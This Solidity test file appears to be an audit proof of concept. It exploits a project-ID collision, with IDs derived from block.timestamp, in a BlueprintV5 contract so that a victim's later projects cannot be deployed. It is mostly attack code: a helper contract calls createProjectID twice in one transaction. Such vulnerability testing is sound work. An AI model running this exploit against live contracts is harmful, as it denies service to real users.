// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MultiCaller_110_L08_r1 {
    BlueprintV5 public bp;
    constructor(BlueprintV5 _bp) { bp = _bp; }
    function createTwice() external returns (bytes32 a, bytes32 b, bool okSecond) {
        a = bp.createProjectID();
        try bp.createProjectID() returns (bytes32 id2) { b = id2; okSecond = true; } catch { b = 0; okSecond = false; }
    }
}

contract Exploit_110_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _freshDeployProbe(address user, bytes32 pid) internal returns (bool ok) {
        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndDeploymentRequest.selector,
            pid, "proposal", "https://server.example"
        );
        vm.prank(user);
        (ok, ) = address(blueprint).call(data);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // projectId derivation uses block.timestamp, collides within a block

        _attacker(attacker);
        _victim(victim);

        // --- Before: victim creates a project and deploys it (normal flow works) ---
        vm.prank(victim);
        bytes32 pid1 = blueprint.createProjectID();
        bool okBefore = _freshDeployProbe(victim, pid1);
        assertTrue(okBefore, "normal flow broken before attack");
        _probe("deployAfterCreateProjectID", address(blueprint), abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndDeploymentRequest.selector,
            pid1, "proposal", "https://server.example"
        ));

        // --- Attack: attacker (or anyone) creates a project via createProjectID ---
        vm.prank(attacker);
        bytes32 pidA = blueprint.createProjectID();

        // Hypothesis L08: attacker contract calls createProjectID twice in one tx
        // (same block.timestamp/sender/chainid -> identical projectId)
        MultiCaller_110_L08_r1 mc = new MultiCaller_110_L08_r1(blueprint);
        _attacker(address(mc));
        (bytes32 id1, bytes32 id2, bool okSecond) = mc.createTwice();
        assertTrue(!okSecond || id1 != id2, "no collision in same tx");

        // --- After: a fresh victim project created via createProjectID can never be deployed ---
        vm.prank(victim);
        bytes32 pid2 = blueprint.createProjectID();
        bool okAfter = _freshDeployProbe(victim, pid2);
        assertFalse(okAfter, "deployment request unexpectedly succeeded after createProjectID");

        _probe("deployAfterCreateProjectID", address(blueprint), abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndDeploymentRequest.selector,
            pid2, "proposal", "https://server.example"
        ));
    }
}
